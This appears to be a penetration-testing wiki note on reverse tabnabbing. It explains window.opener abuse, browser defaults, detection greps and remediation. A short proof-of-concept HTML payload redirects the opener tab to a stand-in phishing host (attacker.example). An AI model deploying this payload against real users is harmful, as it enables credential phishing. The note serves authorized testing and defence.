# Reverse Tabnabbing

Reverse tabnabbing is what happens when a link you clicked keeps a handle on the tab you clicked it from. A page opened via `target="_blank"` (or `window.open()`) without `rel="noopener"` can reach back through `window.opener` and rewrite the *original* tab's location — silently swapping the site you trusted for a lookalike phishing page while your attention is on the new tab. OWASP tracks this as **WSTG-CLNT-14, Testing for Reverse Tabnabbing**, a **WSTG v5.0-dev** case with no equivalent numbered entry in the stable WSTG v4.2 line.

> [!warning] Authorized use only
> The proof-of-concept below rewrites `window.opener.location`. Only host it on infrastructure you control and only point it at applications you are authorized to test — it is a phishing primitive, not a harmless demo.

---

## Overview

The mechanism is `window.opener`: when page A opens page B in a new tab or window (via a link with `target="_blank"`, or via `window.open()`), B receives a JavaScript reference back to A through `window.opener`. That reference lets B — which may be entirely attacker-controlled, or a third-party site an attacker has compromised or can influence — execute `window.opener.location = "https://attacker.example"`, navigating A away from whatever it was showing, with no prompt and no visible change in the new tab. A's user, still looking at the *new* tab, has no reason to suspect the tab they came from just changed underneath them. If the swapped-in page is a convincing clone of a login form, credentials typed there go straight to the attacker — this is the OWASP Cheat Sheet Series' framing of the attack as a tabnabbing variant run in reverse: instead of the new tab being malicious on load, the *original* tab becomes malicious after the fact.

Exploitability depends on the tester (or an attacker) controlling, or being able to influence, the destination of a `target="_blank"` link — either because the application lets users submit outbound links (profile URLs, referral links, embedded content) that render as clickable anchors, or because a legitimate third-party site the application links to is itself compromised. A link to a site you do not control is not automatically exploitable; it becomes a finding when the application's own trust boundary makes that link attacker-influenceable.

### Proof-of-concept payload

The page loaded in the new tab needs nothing more than this:

```html
<html>
 <body>
  <script>
    window.opener.location = "https://attacker.example/phish-login";
  </script>
  <b>Loading...</b>
 </body>
</html>
```

The "Loading..." text buys a plausible moment before the victim glances back at the original tab and finds it has changed.

## Current browser default — verify before you report this as live

**Modern browsers now imply `rel="noopener"` for `target="_blank"` automatically**, which makes plain `target="_blank"` (with no explicit `rel`) non-exploitable in a fully patched browser. Per [MDN's `<a>` element reference](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/a): *"Setting `target="_blank"` on `<a>` elements implicitly provides the same `rel` behavior as setting `rel="noopener"`"* — and the same page notes this is a *newer*-browser behavior, deferring version specifics to its browser-compatibility table.

The version baseline, per the caniuse feature entry `mdn-html_elements_a_implicit_noopener`: **Firefox 79** (mid-2020), **Chromium 88** (early 2021, so Chrome/Edge/Opera from that release), and **Safari** from roughly 2018–19. The WHATWG HTML Standard codifies this behavior, so it is not vendor-specific tuning. OWASP's own WSTG-CLNT-14 text agrees with this framing and describes reverse tabnabbing as *"a legacy issue that does not affect modern browsers,"* while explicitly calling out pre-Chrome-88 builds and Internet Explorer as still exposed.

This changes how the finding should be scoped:

| Scenario | Current risk |
|---|---|
| Plain `target="_blank"` link, no `rel` at all, opened in a current Chrome/Firefox/Safari/Edge | **Not exploitable.** Implicit noopener already applies. |
| Plain `target="_blank"` link opened in Internet Explorer, legacy Edge (EdgeHTML), or an old/unpatched Chromium build (< 88) | **Exploitable.** No implicit protection. |
| `window.open(url)` called from JavaScript rather than an `<a target="_blank">` | **Depends on call form.** The implicit-noopener behavior above is specifically documented for the `<a>` element; a bare `window.open(url)` call does not carry the same guarantee everywhere, so treat script-driven popups as needing an explicit third `windowFeatures` argument (`window.open(url, "_blank", "noopener")`) rather than relying on default behavior. Verify against the current spec/MDN for the engine actually in scope before asserting either way. |
| Non-browser or embedded webview (Electron, older WebViews, some in-app browsers) | **Depends on the engine and its version** — do not assume parity with a current desktop browser; test directly. |
| `rel="opener"` explicitly present | Deliberately opts back into the old behavior — a red flag if found on a user-influenceable link. |

**Bottom line for a report:** on a target whose supported/required browser matrix is current desktop Chrome, Firefox, Safari, or Edge, and where the only vector is `<a target="_blank">` with no `rel` at all, reverse tabnabbing is now a largely historical finding — note it but frame severity as low/informational unless the target's own browser-support matrix includes legacy engines. It remains a live, reportable issue wherever `window.open()` is used programmatically without an explicit `noopener` feature, wherever `rel="opener"` is present, or wherever the application's supported clients include IE, legacy Edge, or an embedded/non-standard webview.

## Finding It

1. **Search rendered HTML for `target="_blank"` anchors** and check the `rel` attribute on each:

```bash
grep -oE '<a[^>]*target="_blank"[^>]*>' page.html
```

Flag any that lack `noopener` (or `noreferrer`, which implies `noopener` per WHATWG) in `rel`, and separately flag any carrying `rel="opener"` — that is an explicit opt-in to the vulnerable behavior.

2. **Search JavaScript for `window.open()` calls** and check whether the third `windowFeatures` argument includes `noopener`:

```bash
grep -rn 'window\.open(' src/ | grep -v 'noopener'
```

3. **Find where the application lets users control an outbound link's destination** — profile URLs, referral links, "share" buttons, embedded third-party widgets — since exploitability requires either that control or a compromised third-party destination.

4. **Confirm live, in the actual browser matrix the target supports.** Host the proof-of-concept payload above, click the flagged link, and watch whether the originating tab navigates:

```javascript
// Console on the *new* tab, opened from the link under test
console.log(window.opener);          // null in a protected browser; a Window object if exploitable
```

If `window.opener` is `null`, the browser already prevented the attack regardless of what the `rel` attribute says — retest in the oldest browser the target's support matrix actually claims to cover before ruling it out entirely.

5. **Retest after any fix** the same way — the console check above is the fastest confirmation.

## Impact

- **Credential phishing on a tab the user already trusts.** The victim never sees a suspicious link — the swap happens on the tab they came from, after they have already mentally moved on.
- **Compounds with any user-controlled outbound link** — comment sections, profile fields, chat messages with auto-linked URLs — turning an otherwise low-severity "we link to external content" feature into a phishing delivery mechanism.
- **Severity is browser-matrix-dependent** — see the table above. Do not report this at the same severity on a modern-browser-only target as on one whose support matrix includes legacy engines.

## Remediation

1. **Add `rel="noopener noreferrer"` to every `target="_blank"` anchor explicitly**, regardless of modern-browser defaults — it costs nothing, and it protects users on any engine that has not caught up, plus it survives a future markup change that drops `target="_blank"` in favor of a scripted `window.open()`.
2. **Pass `noopener` as a window feature on every `window.open()` call**: `window.open(url, "_blank", "noopener,noreferrer")`.
3. **Never emit `rel="opener"`** unless there is a specific, documented reason the opened page needs the `window.opener` reference (e.g. a payment popup that must call back into the parent) — and if so, scope it narrowly and treat that page's trustworthiness as part of the application's own attack surface.
4. **Where the application scripts a same-relationship popup deliberately** (SSO, payment flows), prefer [[postMessage-Vulnerabilities|postMessage]] with an explicit origin check over relying on the opener relationship, and consider `Cross-Origin-Opener-Policy` on the parent document — see [[Cross-Origin-Isolation-Headers]] for how `COOP: same-origin` closes the `window.opener` channel at the document level rather than per-link.
5. **If the target's support matrix includes IE or legacy Edge**, treat every `target="_blank"` link as exploitable regardless of `rel`, since implicit noopener is a modern-engine behavior only.

## References

- [OWASP WSTG (main branch, v5.0-dev) — Testing for Reverse Tabnabbing (WSTG-CLNT-14)](https://github.com/OWASP/wstg/blob/master/document/4-Web_Application_Security_Testing/11-Client-side_Testing/14-Testing_for_Reverse_Tabnabbing.md)
- [OWASP Cheat Sheet Series — Tabnabbing (HTML5 Security Cheat Sheet)](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#tabnabbing)
- [MDN — `<a>`: The Anchor element, `target` attribute and Security and privacy section](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/a)
- [caniuse — `target=_blank` implies `rel=noopener` behavior](https://caniuse.com/mdn-html_elements_a_implicit_noopener)
- [About rel=noopener (mathiasbynens.github.io)](https://mathiasbynens.github.io/rel-noopener/)

## Related

- [[Cross-Origin-Isolation-Headers]] — `Cross-Origin-Opener-Policy` closes the same `window.opener` channel document-wide; this note's bystander coverage before this note existed
- [[Open-Redirect-Exploitation]] — the delivery half when the attacker-controlled destination itself is reached via a redirect rather than a direct link
- [[postMessage-Vulnerabilities]] — the safer alternative to relying on a live opener/opened relationship
- [[Clickjacking]] — a different framing-based abuse of a trusted page's UI, not the same mechanism but often reported alongside
- [[XS-Leaks]] — other information leaks available through a surviving `window` reference
